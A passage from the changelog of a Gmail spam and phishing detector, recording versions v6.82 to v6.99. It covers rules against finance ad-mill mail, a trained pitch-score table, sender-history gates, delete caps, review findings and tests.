  email from a brand-new sender can be deleted. Watch the Raw Log for `Rule 13` and `Rule 14` rows; kill switch:
  `BAYES_RULE_ENABLED = false` turns Rule 14 off without touching anything else.
- **Fixes from the panel review of this change.** (a) Rule 13 had no gate at all; it now has Rule 14's exact-address
  no-history gate on every path (live, recheck, held-mail, Spam folder), so it cannot delete mail from a sender you
  already read. (b) **Delete cap**: at most 5 Rule 13/14 deletes per execution (`WEAK_RULE_DELETE_CAP`, `State.gs`);
  the surplus is quarantined and logged, so a bad table or needle shows up as a batch under the `Phishing` label
  instead of eating a newsletter run. Other deleting rules are untouched. (c) Recovery steps are documented in the
  README; the Raw Log "Rule Triggered" column already separates `Rule 13` / `Rule 14` rows for filtering.
  Declined: a score-600 first-delete bar (the mills score 587 to 609), a bulk-fingerprint requirement (it loses 4 of 6
  mills), a theme requirement (Republic Signal scores 0 themes); and removing the Delray needle, which is backed by
  5 spam fixtures (decoded; a raw grep misses them because the mail is encoded).
- **Fixes from the L5 review of this change.** (1) The Gmail Spam-folder review reads signals directly and skipped
  Rule 14's no-history gate, so it would have deleted Gmail-misfiled mail from a sender you know in the same run:
  `senderHistoryForRule14()` is now shared and the Spam-folder path treats `pitchScore` as corroboration only when the
  history is exactly "none". (2) The post-deploy recheck deletes Rule 13 and 14 matches only when the message is
  UNREAD and UNSTARRED; mail you read or starred is held instead. (3) A cached "no history" answer for an ADDRESS now
  expires in 3 days (domains stay 30), because it now guards a delete.
- **Tests.** The exhaustive sweep has no corroboration exemptions again; both rules are asserted to delete behind the
  archive, to quarantine without one, to be in `DESTRUCTIVE_RULES` and not in `QUARANTINE_RULES`, to corroborate, and to
  be archived then deleted by the post-deploy recheck (and a Rule 14 candidate with history is not).
- **Not changed.** The log-only observers from v6.91 to v6.96 still run (`observeShadow`, the `Shadow` tab); they
  share the 3-search history budget with Rule 14's gate and were not touched in this release.

## v6.99.0

**Rule 14: a trained finance-pitch score quarantines the genre instead of one more patch per sighting.**
On. Quarantine only; never deletes.

Eleven releases in 14 days (v6.81 to v6.98) each fixed one miss of one genre, and each keyed on something
the mill rotates for free. Twenty specialist reviews and a mutation test (12% of 474 mutants of the six recent
misses evade every shipped signal; a brand-plus-address swap alone beats 3 of 6) agreed: score the whole mail.

- **Signal 17 `pitchScore`**: List-Unsubscribe present AND the score reaches 550. The score is the sum of the
  20 largest weights among the mail's words (3+ letters; link hosts are tokens too, but the current table holds none) (`bayesTokens()` / `bayesScore()`,
  Text.gs; table `BAYES_TABLE` in Patterns.gs: 121 tokens, 2.2 KB, **positive integers only**).
- **`scripts/train_bayes.py` generates the table.** A miss is data: add the .eml, rerun, commit.
  `--holdout 2026-10-23` trains only on mail dated before the cut and scores the rest.
- **Rule 14** (last in the cascade): in `QUARANTINE_RULES`, not corroborating (same reason as Rule 13), and demands
  in `analyzeMessage()` (the one choke point: live, cleanse, recheck, held-mail) that the sender has NO history with
  you. Only an answer of exactly "no history" convicts; "has history" is left alone; "unknown" (lookup budget spent,
  or an address we will not query) leaves it alone AND reports it unevaluated so it is retried, not stamped clean.
- **The history key is the full sender ADDRESS**, not the domain (found by a test): a mill sends as
  `<name>.<brand>@email.cyberimpact.com`, and you have very likely read another Cyberimpact tenant's mail, which would
  have switched the rule off for every mill on that ESP. The address is allowlisted before it reaches a Gmail query,
  cache keys are short hashes (a rotating local part cannot fill the Script Properties store),
  `senderHasHistory()` now needs `is:read` and excludes the quarantine label.
- **What two reviews found in the first build, and what changed.** The first table was signed and trained on 29
  short, synthetic ham: it had learned length and boilerplate (heaviest tokens `llc`, `conditions`, `could`,
  `company`), ten realistic marketing emails scored 536 to 598 (the mill's band), and appending five ordinary words
  dropped a spam score from 616 to 317. Fixes: ten long realistic bulk ham fixtures
  (`tests/ham_examples/Realistic bulk ham - *.eml`), a **positive-weights-only table** (padding cannot lower a
  score: 623 stays 623), a leaner table (weights of 2.5 nats and up), and numeric JS/Python parity on every fixture.
- **Measured, with the first build's mistake in mind.** (a) Temporal holdout, trained only on mail dated before
  2026-10-23: the six misses since then score **587 to 609** against 550 (Republic Signal, which scores zero on
  every other rule, 605); the two later spam it misses are other genres. (b) **Ten marketing emails the table never
  saw** (the reviewers' false-positive set: brokerage promo, fundraiser, gold dealer, crypto digest, insurer, alumni
  appeal, receipt-with-marketing...): **466 at most**. That is not a margin: a final review wrote ten dense marketing mails knowing the table and they scored 576 to 622, and ordinary long English sits near 400 to 500, so the bar is 550 and the no-history gate carries real weight. (c) Leave-one-out over the fixtures: 43/74
  spam at or over 550; the one ham over 550 is the nonprofit-newsletter fixture (577), which has no
  List-Unsubscribe header in the fixture and so is not convicted; a real one with the header and a new sender would be.
- **`exportHamScores()`** (Maintenance.gs, run once by hand): scores up to 400 of your kept inbox threads inside Gmail,
  on the same text Signal 17 scores, and writes a `HamScores` tab: bucket counts and, for scores >= 200, only the score,
  sender domain and Gmail message id (no subject, body or address). It is the real false-positive measurement; run it
  and read the tab if Rule 14 quarantines something you wanted, and move the threshold from that.
- **Tests.** The exhaustive sweep is 18 booleans (1,310,720 combinations) with Rules 13 and 14 the only corroboration
  exemptions; **numeric score parity JS vs Python on every fixture** (a tokenizer or sort drift turns it red, injected
  and confirmed); padding resistance (appending 400 ordinary words never lowers a score; every table weight is
  positive; the Python loader refuses a negative one); the kill switch; the gate (none, known, unknown, ESP-domain-known
  but address unknown, address injection, hashed keys, the history query text); quarantine ops.
- **Known weaknesses, stated plainly.** The score still measures length plus marketing vocabulary (a final adversarial review got 10 of 10 dense, table-aware marketing mails over the old bar of 500). A new nonprofit or marketing sender that carries List-Unsubscribe and has
  written words like a pitch is quarantined until you restore it (it stays in All Mail under the `Phishing` label).
  A mill that drops List-Unsubscribe or stops writing a finance pitch escapes. The 64 KB scan cap can be padded past.
  The history cache still grows one hashed key per address checked. `is:read` means a first issue you have not read yet
  counts as "no history". The ham is mostly synthetic; `exportHamScores()` is how to measure the real rate.
- **Not in this release** (reviewed, left for later): a permanent mutation-evasion suite in CI (a workflow change, a
  deploy-path edit), a daily digest of held mail with one-step restore, retraining from real kept-mail word counts.

## v6.98.0

**Rule 13: a known mill footer address now acts instead of being logged. It quarantines.**

The v6.97.0 miss ("Over 100 banks already rigged against Americans") was tagged
`themes=4 postal=fwy` by the log-only observers seven minutes after it arrived, and nothing
acted on the tag. v6.97.0 only blacklisted that one brand: with a fresh brand the same email
scores zero on every shipped signal (15/15 mutants of it did in review). Four reviewer
personas (Google, Yahoo, Stanford, Waterloo) and two adversarial rounds killed sender-shape
rules (8 of 12 constructed legitimate emails convicted: Constant Contact / Cyberimpact tenants
share that shape) and wording rules (13/15 single-change evasions). What survived is the
postal address CAN-SPAM requires the mill to print. A final panel (scored 71/100, conditional)
and an L5 code review of the diff then forced the changes marked (review) below.

- **Signal 16 `millFooterAddress`**: a `MILL_POSTAL_NEEDLES` address (renamed from
  `SHADOW_POSTAL_NEEDLES`, now decision data) in text the sender wrote, AND a `List-Unsubscribe`
  header. `stripQuotedAndForwarded()` (new, Text.gs) drops `>` lines and cuts at the first
  forwarded / original-message / "On ... wrote:" marker or Outlook `From:`/`Sent:` block, so a
  friend's "is this a scam?" forward or a Google Groups reply does not fire. Matched on word
  boundaries after `normalizeAdText()`.
- **Rule 13** (last in the cascade, in `makeVerdict()` and `getRuleFromSignals()`): in
  `QUARANTINE_RULES`, not `DESTRUCTIVE_RULES`, so it archives under the `Phishing` label and
  never deletes (its Raw Log row says `SPAM_DETECTED`). Not in `RECHECK_DELETE_RULES`, so the
  post-deploy recheck only holds mail already in the inbox (under `SuspectedSpam`).
- (review) **Rule 13 does NOT corroborate a Gmail Spam-folder verdict.** The first build
  listed it as strong to keep "every inbox conviction corroborates" true; the L5 review showed
  that turns a recoverable quarantine into a same-run permanent delete of Gmail-misfiled mail
  with no 7-day grace. The exhaustive sweep now names Rule 13 as the single exemption.
- (review) **The 5005 LBJ needle carries its suite** (`suite 350`): that address is a
  multi-tenant tower, every mill fixture prints that suite, and a new ham fixture (a tax
  firm in suite 1200 with `List-Unsubscribe`) pins that a neighbour does not fire. Each
  needle now has a review date and a note on which are mail-drop addresses.
- (review) **JS and Python `stripQuotedAndForwarded` were not equivalent** (`.` and `\s`, `/i`
  folding of U+017F, the BOM). Both now lower-case, use `[^\n]` and an explicit whitespace
  class, and a shared 9-case corpus is pinned in both test files.
- Measured on the fixtures: the address alone matches 24/66 spam, 0/29 ham, 0/8 scam; Signal 16
  fires on 22/66 spam, 0/29 ham, 0/8 scam, 1/3 Spam-folder (the Heart Doctor fixture: spam that
  Gmail also flagged, now an inbox quarantine as well). No fixture is decided by Rule 13 alone
  (earlier rules catch them); a fresh-brand rewrite is, in a unit test.
- Tests: the exhaustive sweep grows to 17 booleans (655,360 combinations) and pins Rule 13's
  name; targeted assertions cover fires-on-a-fresh-brand, never-deletes, quarantine ops,
  forward / quote / Outlook block / no List-Unsubscribe / folded and lower-case header /
  `List-Unsubscribe-Post` alone / header text in the body / other suite / word boundary /
  size scaling. Fault-injected on a scratch copy, each turning the suite red: dropping the
  `List-Unsubscribe` gate, the quote strip or the Outlook rule; making Rule 13 delete or
  corroborate; removing the suite from the needle.
- Known evasions, cheap for the mill and NOT closed: a new address; the address as an image;
  no `List-Unsubscribe`; printing its footer as `> ` lines or putting a fake `On x wrote:` above
  it; padding the body past the scan cap; HTML-only mail (newlines collapse, so quote stripping
  does nothing). Not built: the panel's "no sender history" condition needs a Gmail search,
  which a signal that the Python mirror must reproduce cannot make.

## v6.97.0

Blacklist `macroviewdigest.com`. "Over 100 banks already rigged against Americans" reached
the inbox: the Trend Watchers Lab mill (its footer says so) under a new brand, with three
"Sponsored by" credits but no "Sponsored Content" heading, so Signal 14 could not fire.
Sends as `daily.mvd.macroviewdigest.com@email.cyberimpact.com`; Signal 15 matches the brand
behind the relay (Rule 12, which `RECHECK_DELETE_RULES` deletes after a Drive archive), so
the copy already in the inbox is removed within one trigger cycle.

## v6.96.0

Log-only observer for the repeated-link tell, and a Shadow-tab writer that proves itself.
Changes no verdict, label or delete.

The Republic Signal pitch (v6.95.0) scored zero on every behaviour signal; what it had was
structure: one tracking link repeated 9 times through the prose. `observeShadow()` now tags
`ctarep=<exact>/<host+path>` when one URL repeats 6+ times in a bulk-service mail from a sender
with no history (plain body first, HTML anchors only if the plain body is under the bar,
compared not summed; counted by exact URL AND by host+path so a per-link token in the query
cannot dodge it; a spent history budget logs `hist=unk` instead of dropping the hit). Only the
HOST is recorded, never the URL (recipient address and tokens). Panel of four reviewers
(false-positive constructor, reformed spammer, implementation, observability) on 2026-11-04:
log-only, threshold 6, no Python mirror (an observer tag is not a signal, so Phase 7 does not
see it).

The Shadow tab had never been created in production, so nothing proved its writer worked.
Now: one `selftest` row per SCRIPT_VERSION written through the real path (its tag says
whether the repeat counter still counts); rows over the 50-per-run cap are counted into a
`DROPPED=n` row instead of vanishing; the grid is grown before writing (a new sheet has 1000
rows and the cap is 1000 data rows + header, so the last write landed off the grid and threw
into a catch that counts nothing); a missing `SPAM_LOG_SHEET_ID` says so in the log; new
columns Repeat, RepeatHost, Hist, Src. A broken sheet is retried hourly, not every cycle.

Nine faults injected into a scratch copy (threshold, fragment strip, summed sources, counter
off by one, key set before write, no grid growth, no DROPPED row, null history dropped, no
host+path key); each turned a check red.

## v6.95.0

Blacklist `republicsignal.com`. A Stansberry investment pitch ("It's finally happening –
do not ignore") reached the inbox: bulk via SES/Iterable, but zero clickbait, fear,
marketing or from-name hits, so no rule fired. Blacklisted + bulk is Rule 1, which
the post-deploy recheck deletes (`RECHECK_DELETE_RULES`), so mail already in the
inbox is removed within one trigger cycle. Fixture added (scrubbed). The structural
tell for this ad-mill family follows separately.

## v6.94.0

**Shadow hits are written to a "Shadow" tab in the Spam Intelligence Log, so they can be read.**

The v6.91.0 and v6.93.0 observers wrote only to the Apps Script Executions log, which
nothing outside the Apps Script editor can read (the `script.processes` scope is not
on the clasp login; see apps-script-has-no-readable-log-channel). Their output reached
nobody who could judge it. Each hit is now also buffered and written once per run to
the `Shadow` tab: DetectedAt, Version, Tags (`themes=`, `postal=`, `unsolicited`,
`doclure=`), FromDomain, Subject, MessageId. One Sheets call per run and none when
nothing was observed; at most 50 rows per run; the tab is trimmed to the newest 1000
rows; cells go through `escapeSheetCell`; `flushShadowRows()` swallows its own errors
and runs before the heartbeat in `processInbox()`'s `finally`. No verdict, label or
delete changes. The `SHADOW` log line is kept.

## v6.93.0

**A log-only observer for brand-less "view the document" phish. It changes no verdict.**

The Kelowna phish (v6.92.0) had a button reading "VIEW PDF ONLINE" and no brand, so
Signal 7 (which needs a brand key in the link text) could not see it; v6.92.0 only
widened the subject pattern by one word. An L7 security review of a generic Signal 7
branch found the shape is identical to legitimate white-label portal mail (a CPA's
"Jane sent you a document" with a button to `firm.taxdome.com`), that bank and
accounting senders use sibling domains the suffix-based alignment test calls
unrelated, and that button text, `bit.ly` and a sender-aligned host each evade it for
free. It was validated on n=1 across 103 fixtures. So nothing convicts, labels or
deletes. `observeShadow()` adds `doclure=<root>` to the existing `SHADOW` line when:

- a lure phrase is in the subject or first 2000 plain-text characters;
- an anchor's normalized text is a document-viewing button (verb + pdf/document/file/
  statement, whole string, <= 40 characters; bare "online" is not a noun);
- its host is http(s), not an IP, not a link wrapper, and its registrable root differs
  from the sender's (`registrableRoot()`, not host suffix);
- neither sender nor link is in `DOC_LURE_TRUSTED_ROOTS` (about 45 portal, accounting,
  e-sign and transfer roots); the sender is not free-mail; the subject is not Re:/Fwd:;
  and the mail is not bulk-service (real portal mail from a firm's own domain is).

Read the Executions log for `SHADOW ... doclure=` lines for a couple of weeks; promote
to a QUARANTINE rule (never delete, and not the `brandMismatchedCta` flag, which is a
strong Spam-folder corroborator) only if it never hits wanted mail. Only the Kelowna
fixture fires across the 64 spam, 8 scam, 28 ham and 3 Spam-folder fixtures. Three
guards were fault-injected (trusted roots, root comparison, Re:/Fwd: skip); each failed.

Limit: it observes mail judged NOT spam in the inbox. A phish Gmail sends straight to
Spam is never shown to it.

## v6.92.0

**"Shared a *new* document with you" is now service impersonation.**

A phish from a hijacked Kelowna workwear mailbox ("Kelowna shared a new document
with you.", link to an unrelated domain) sat in Spam awaiting its 7-day grace
period. Signal 6 matched `shared a (file|document|folder) with you`, and the one
word "new" defeated it, so nothing corroborated Gmail's verdict. The pattern now
allows an optional `new `. Senders at the Google/Microsoft/Dropbox/Box/Notion/
Atlassian domains stay exempt. Adds the scrubbed email as a spam fixture.

Not changed: other services that say "shared a file with you" from their own
domains (Adobe, Canva) already matched the old pattern; "new" adds little to that.

## v6.91.0

**A log-only shadow observer for the finance-ad family. It changes no verdict.**

After the dailyfinbrief.com miss, four reviewers (an L7 engineer, a reformed
spammer, a first-principles pass and an audit) agreed that a theme-counting RULE
is wording-bound, overlaps ordinary finance news, and cannot be measured: every
spam fixture is already convicted by another rule, and the 28-fixture ham set is
synthetic. So nothing here convicts, labels or deletes. For mail judged NOT spam,
`observeShadow()` (Thread.gs) writes one `SHADOW` line to the execution log when:

- `themes=N`: 3 or more of six bounded theme families fire (fear for your own
  money, borrowed authority, suppressed truth, fake deadline, mass-scale numbers,
  asymmetric upside), after NFKC, then NFD with combining marks, variation
  selectors, the Hangul filler and tag characters stripped (a fault-injected test
  found NFKC fuses `r` + U+0301 into one letter, so the strip must come after
  decomposition);
- `postal=...`: a footer address in `SHADOW_POSTAL_NEEDLES`, the four street
  addresses that repeat across several brand domains in the spam fixtures
  (registered-agent addresses such as Wilmington 9th St are left out: thousands of
  legitimate firms share them);
- `unsolicited`: bulk + 2 weak points + nothing ever sent to the sender's domain
  and no mail from it older than 2 days. The lookup is cached 30 days per domain in
  Script Properties and capped at 3 new domains per execution.

Read the Executions log for `SHADOW` lines for a couple of weeks, then decide
whether any of the three earns a rule. The observer swallows its own errors and
makes no write other than the log line and the cached history answer. Every
pattern is bounded; five adversarial 100 KB bodies scan in well under a second.

## v6.90.0

**The held-mail pass leaves alone what the owner touched, and stops re-logging.**

A post-v6.89.0 audit found three gaps in `recheckHeldMail()`. It would delete a
held thread the owner had starred, or labelled by hand (any label that is not one
of the detector's own `CONFIG.*Label` names); only moving the mail back to the
inbox exempted it. And with no `SPAM_LOG_FOLDER_ID` it still called
`accumulateLogEntry()` before the archive gate, writing a fresh `FALSE_NEGATIVE`
row for the same held thread on every cycle for two days. Now: a starred message
or a user-applied label skips the thread with no write, and an unset archive
folder stands the whole pass down. Each guard was fault-injected and fails its own
test when removed.

## v6.89.0

**Held mail that now matches a delete rule is deleted.**

The reported dailyfinbrief.com ad was HELD by v6.87.0's recheck, which archives
a thread out of the inbox under `SuspectedSpam`. v6.88.0 made the recheck delete
Rule 1, but that recheck searches the inbox only, so it never saw the held copy
and the user had to trash it by hand. New `recheckHeldMail()` runs in the same
maintenance step and applies the same policy to `SuspectedSpam` threads that are
out of the inbox, from the last 2 days: only the rules in `RECHECK_DELETE_RULES`
(now a file-scope constant shared by both passes), only single-message threads,
archive to Drive first. A thread that does not qualify is left alone with no log
row and no relabel. Older held mail and mail the user moved back to the inbox are
out of scope.

## v6.88.0

**The post-deploy recheck deletes Rule 1 matches, not only Rules 11 and 12.**

v6.87.0 blacklisted `dailyfinbrief.com`, but the reported email was already in
the inbox, so it took the recheck, which HELD it (only Rules 11 and 12 delete
there) and left the user to trash it by hand. `RECHECK_DELETE_RULES` now also
holds `'Rule 1'` (bulk + blacklisted sender). The guards are unchanged: the
message is archived to Drive first (no copy: quarantined and held), only
single-message threads are deleted, and only mail from the recheck window.

Cost, accepted at the user's explicit request: a blacklist entry added later now
also deletes matching mail from the last 2 days that was already read.

## v6.87.0

**`dailyfinbrief.com` is blacklisted.**

"E.O. 14330 Opens Those Accounts To Private Markets", From "401k Rule Live -
Daily Brief | Evening Ed." <mail@signal.dailyfinbrief.com>, sat in the inbox. An
ad for Brownstone Research ("This message contains promotional content in
partnership with Brownstone Research", "before we take it down") sent through
SES/Iterable. It scored `bulk`, `marketing` and `headlineFromName` and no
rule: two weak behaviours, an unknown domain, an ad disclaimer Signal 14 does
not match, and a Reply-To without the relay shape Signal 15 needs.

The domain is an ad mill, so it joins `DEFAULT_DOMAINS.suspicious`: bulk +
blacklist is Rule 1. No rule or signal changed. Fixture added.

Mail already in the inbox takes the post-deploy recheck, which HOLDS Rule 1
(only Rules 11 and 12 delete there); it is deleted by hand or on its next
live evaluation.

## v6.86.0

**Rule 12: a blacklisted brand domain hiding behind an ESP relay is deleted, whatever the email says.**

The same ad mill (Trend Watchers Lab, via Cyberimpact) reached the inbox three
times in four days, each time because Rule 11 is bound to the WORDING of its
template and the mill rewords it (v6.81.0, v6.83.0, v6.85.0). Each fix was one
label wide. What never changed is the sender: `<name>.trendwatcherslab.com@email.cyberimpact.com`
with `Reply-To: support@trendwatcherslab.com`. The sender blacklist cannot see it,
because it matches the *sending* domain, which is always the ESP's; and Rule 1 also
needs a bulk fingerprint, which a shared ESP deliberately is not (it would expose
every legitimate tenant to Rules 1-3).

**Design, after a review that had to construct false positives** (22 messages run
through the shipped code): Signal 15 `blacklistedRelayIdentity` fires when a
Reply-To host (any address in the first `Reply-To:` header, within `getRawHeader()`'s
200-char cap) is on the blacklist AND the sender has the relay shape (the From
mailbox is, or ends with `.`, that host, which is not the sending host). The shape
stands in for Rule 1's bulk prerequisite. Rejected, with the reproduced reason:

- *Set `bulk` for relay-shaped mail* (A3): a legitimate Cyberimpact tenant with one
  clickbait-ish subject became Rule 3, a permanent delete.
- *Reply-To on a blacklisted host alone* (A2): deleted a colleague on Gmail, a
  mailing list and a friend forwarding a mill mail.
- *Let Rule 11's relay shape convict with fewer credits* (B): would delete the
  editorial digests an earlier review already built false positives from.

`trendwatcherslab.com` is added to `DEFAULT_DOMAINS.suspicious`. **A new brand is
one blacklist line, addable at runtime with `addToBlacklist()` and no deploy.**

**Disposition.** The reviewer recommended quarantine; this deletes, like Rule 1 (the
other blacklist rule) and as the user has asked of every rule like it, behind the
same Drive-archive gate (no archive: quarantined). On the live path the first message
from a listed mill is deleted on arrival. It is ALSO in `RECHECK_DELETE_RULES`, so mill
mail already in the inbox when a blacklist line lands is removed by the post-deploy
recheck (single-message threads only, archived first); a first draft HELD it there,
reasoning that a runtime entry must not retroactively delete mail already read, and
the outcome review showed that leaves such mail for the user to trash by hand and
does not hold for the entry this ships. The cost is accepted and bounded: mail from the
last 2 days that the script itself stamped, from a relay-shaped sender whose Reply-To
host is a FULL-DOMAIN blacklist entry.

**Attacker review, then fixes.** Reproduced against the shipped code: dotless
blacklist entries (`financebuzz`, `investorplace`, `weissratings`, ...) have
host-SUBSTRING semantics in `addressMatchesDomain()`, so an unrelated relay
tenant such as `financebuzzfans.org` or `realinvestorplace.co.uk` would have been
deleted; user-added dotless and `a@b.com`-style entries had the same overreach.
Signal 15 now counts only FULL-DOMAIN entries (a dot, no `@`). Also closed: a decoy
Reply-To address anywhere in the (200-char) header (the first draft's 10-address cap
was itself a free evasion, so it is gone), a trailing dot, and a zero-width character
after the host. A third party cannot get someone else's mail deleted: firing needs
the From local part to embed the blacklisted Reply-To host, which only the sender
controls.

**Not closed, each pinned by a test as a known gap** (cheapest first, given the mill
has kept this From shape and Reply-To for three rewordings): `Reply-To :` with
whitespace before the colon (`getRawHeader()` is shared with `Delivered-To`/`To`/`Cc`,
and Signal 13 fires only when `Delivered-To` is ABSENT, so loosening it could flip
that signal toward a false positive; deliberately not touched); a From mailbox that
stops embedding the brand host; a Reply-To on a subdomain while the mailbox embeds
the parent; dropping Reply-To; a second `Reply-To:` line; a display name past the
200-char cap. A fresh brand domain also escapes until a line is added; that is the
cost this design accepts in exchange for no wording dependence.

A synthetic fixture (`Relay mill mail with an unrelated template.eml`) has none of
the mill's template wording and is convicted by Rule 12 alone. Sweep: 16 booleans /
327,680 combinations; `EXPECTED_SIGNAL_COUNT` 17.

## v6.85.0

**Rule 11 now accepts the "Ad by <name>" credit label. It is the third reword of this mill's template in four days.**

2026-10-26 10:34 PDT: "Trump Doesn't Want You To Know This..." (Trend Watchers Lab,
via Cyberimpact, the same sender as the v6.81.0 and v6.83.0 misses) reached the
inbox and was stamped `SpamChecked`. It carried the disclaimer, the advertiser
sentence and the "Sponsored Content" heading, so the strict shape was one step
short: its four credit lines read `Ad by Brownstone Research`, not `Sponsored by
...`, and pattern 3 only knew the second. The real HTML, fetched from the live
message (not the user's paste), shows `<i>Ad by <strong>Name</strong></i>` x4, zero
`sponsored by`; the current code scored it not-spam with one clickbait point.

**Design, after a review that had to construct false positives.** The first idea
was one wider credit pattern for both shapes, `(sponsored|promoted|ad) by`. The
reviewer reproduced legitimate bodies that it deleted: a finance newsletter with
three "Ad by Fidelity/Schwab/Vanguard" credits and a local-paper digest with
"Promoted by <business>" credits, both on a relay sender, which the RELAY shape
(no advertiser sentence) would convict. So:

1. **New pattern 4** (`/(?:sponsored|(?<![a-z0-9-])ad)[ -]by/`) is the credit label
   for the STRICT shape only, where the advertiser sentence is the guard.
   **RELAY keeps pattern 3** (`sponsored by`) and three of those. "promoted by" is
   not added. The lookbehind is on `ad` alone ("bad by", "head by", "pre-ad by"
   do not count); putting it on "sponsored" too broke a pinned case (two credits
   glued together in the tags-deleted view), which a first build caught.
2. The credit count for STRICT is `count(4) >= 2`; RELAY is unchanged.

**Fixture, scrubbed by construction (the repo is public).** Built from the real
message's HTML: CSS, comments, attributes, link paths and tokens removed, hosts
kept (the link graph reads them), recipient replaced with `reader@example.com`.
Proof it is the same message to the detector: the full signal set of the real HTML
and of the scrubbed file are identical (clickbait + Rule 11). Audited for the
recipient, base64/URL-encoded forms, long tokens, the client id: none present.
Not verified: this message's `Reply-To` (the connector returns none); the fixture
uses `support@trendwatcherslab.com`, as on the previous message from this sender.
Strict shape does not read it.

**End state.** The message is in the inbox with `SpamChecked`, one message, so it
goes through the post-deploy RECHECK (v6.84.0 deletes Rule 11 there, archived to
Drive first), not the live path. A test drives that path on the fixture. Whether
the deployed recheck actually removed it is checked after the deploy, not claimed
here. Evasion remains rewording: this fix is one label wide.

## v6.84.0

**The post-deploy re-check now deletes a Rule 11 match instead of only holding it.**

The v6.83.0 deploy re-checked the inbox, matched the AutoCamp ad it was built for,
logged it (Raw Log row: `FALSE_NEGATIVE`, `Rule 11`, with the archived `.eml`) and
**held** it (archived out of the inbox, `SuspectedSpam`). It was not deleted: the
re-check path has held everything since v6.48.0, and the user, who had asked for
this template to be deleted, had to trash it by hand. Detection and logging were
correct; only the last step was missing on this path.

- `recheckRecentSpamChecked()` takes `RECHECK_DELETE_RULES = ['Rule 11']`. A match
  is archived to Drive (`accumulateLogEntry`), then routed through
  `disposeDetectedMessage()`, which deletes only with a successful archive.
- Every other rule still only HOLDS on this path. The v6.48.0 reasoning (a
  pattern deployed minutes ago must not destroy mail the user already kept)
  stands for them; Rule 11 is the exception because the user named the template
  twice as mail to delete and its conditions are the narrowest of any rule.
- A thread with MORE than one message is held, never deleted (panel review): only
  `messages[0]` is judged, so a later message may be the user's own reply. Single-
  message ad mail, the case Rule 11 exists for, is unaffected.
- No Drive archive: `disposeDetectedMessage()` quarantines, and the thread is then
  held, as before.
- The summary line now reads `N newly-matching email(s) ... M deleted (Rule 11 only,
  archived first), K held`.

Blast radius: the re-check covers the last 2 days of inbox mail carrying
`SpamChecked`, at most 20 threads (50 on the forced post-deploy cycle), and only
the Rule 11 conditions can delete.

Tests: 10 new assertions in `test_disposition.js` (Rule 11 deletes after the Drive
write, in that order; no archive holds; Rule 1 still holds; the summary line).
Five faults injected on a scratch copy (allowlist widened to Rule 1, allowlist
emptied, archive gate bypassed, no `continue` after the delete, multi-message
guard removed), each red.

## v6.83.0

**Rule 11 now catches the same ad network's reworded variant. It still deletes.**

2026-10-24: "$150M+ in revenue: invest in AutoCamp" (Trend Watchers Lab, via
Cyberimpact, the sender of the v6.81.0 miss a day earlier) scored one clickbait
point and nothing else. Its disclaimer read "This is a **paid** advertisement"
and it carried no "promotional messages from this advertiser" sentence, so
Signal 14's four literals matched two.

1. **Literals became patterns** (`SPONSORED_AD_PATTERNS`, was
   `SPONSORED_AD_PHRASES`).
2. **Two shapes.** STRICT is unchanged in spirit: disclaimer, heading, the
   advertiser sentence, 2 credits. RELAY drops the sentence but requires 3
   credits AND the sender shape of an ad mill on an ESP relay: the From mailbox
   is `<brand-domain>@<esp>` (local part ends in the Reply-To domain) and the
   Reply-To is on a different domain. Authentication cannot separate a mill from
   a tenant (the ESP signs for both); structure can.
3. **Deletes, not quarantines**, at the user's explicit call.
4. **Text is normalised first** (`normalizeAdText`): entities, NFKC, lookalike
   Cyrillic/Greek letters, dash variants, zero-width characters, Unicode spaces.
   Matched on three views: plain body, HTML with tags as spaces, HTML with tags
   deleted (a tag inside a word glues back together).

### Panel review (PR #25), round 1 -> fixes

Four reviewers; three said FAIL. Everything below was reproduced before it was
fixed, and each fix has a test that fails without it (7 + 7 faults injected on
scratch copies).

- *Draft accepted "the disclaimer twice" instead of the sentence.* Editorial
  digests with two labelled ad blocks were deleted. **Removed.**
- *`this is an ad hoc group` counted as a disclaimer.* **Fixed.**
- *`sponsored&nbsp;by` / `&#160;` hid the credit.* **Entities decoded.**
- *Thin, narrow, ideographic spaces; zero-width characters in words.*
  **Collapsed / stripped.**
- *`split()` counting is corrupted by a capture group.* **A test asserts none.**

### Round 2 -> fixes

- *"This is an ad-free edition" / "an ad blocker tip" / "ad-supported" still
  matched; a brand's own tenant with the relay shape would be deleted.* The long
  form refuses a following letter/digit/hyphen/" blocker"; the short form must
  END its clause. **Fixed.**
- *The relay gate carries all the weight.* Relay now needs **3** credits, one
  more than strict.
- *Evasions: a tag inside a word, Cyrillic o, full-width letters, a non-breaking
  hyphen for the space.* **All closed**, each verified by running the shipped JS.
- *Per-recipient ESP tokens in the public fixture* (`Return-Path`, `X-CI-RP`,
  `List-Unsubscribe`, ~18 tracking links). **Scrubbed to `REDACTED`.**
- *Python `_header_addresses` split on a wider `\s` than JS.* **Explicit class.**
- *Reply-To lists, duplicate headers, non-ASCII hosts, folded headers.* A table
  of cases, asserted in both languages.

### Declined, with reasons

- **Allowlist of known ESP relays.** The mill can change ESP in a day; the sender
  *shape* is the tell, and it is already required.
- **Conviction on `Precedence: bulk` + one-click unsubscribe + a "SPONSORED"
  label, without the text.** Every newsletter carries those headers. That is the
  scored classifier (proposed separately), not a tweak to this rule.
- **A 7-day hold before deleting.** The owner decided Rule 11 deletes; the Drive
  archive remains the recovery path.
- **Credits "inside `<i>`/`<em>`".** Layout-specific; a one-line template change
  defeats it.

### Post-deploy check

The forced re-review after a version change cannot delete (the recheck only
holds). To prove nothing legitimate was deleted: filter the Raw Log for
`SPONSORED_AD_TEMPLATE` rows after the 6.83.0 stamp and read every sender, then
look at the `SuspectedSpam` label for unexpected senders. Result: see the PR.

Fixture: `AutoCamp Reg CF ad from Trend Watchers Lab.eml` (recipient and
per-recipient tokens scrubbed).

Known limits: cheap to evade by rewording heading/credit/disclaimer, image-only
credits, or a different sender shape. `sponsored by` is unanchored (it also
matches inside a longer word). The earlier v6.81.0 fixture still carries
per-recipient tokens (tracked separately under the public-repo exposure).

## v6.82.0

**Three maintenance gaps the v6.81.0 reviews found are closed. No rule changed, and nothing new can be deleted.**

All three were reported as unchanged, low-probability gaps rather than live
failures; each now has a test that fails when the fix is removed.

1. **Body extraction was an unguarded computation on attacker-supplied HTML.**
   `sanitizeInput(plainBody).trim() || stripHtmlTags(html)` sat outside every
   try. (It was not the only unguarded line in `collectSignals()`: the fetches
   before it are meant to be retried, and `sanitizeInput` and
   `extractEmailAddress` are unguarded too but not known to throw on a string.)
   A throw here would recur on every retry and discard the sender, subject and
   link-graph signals along with the body ones. It is now guarded: the body is
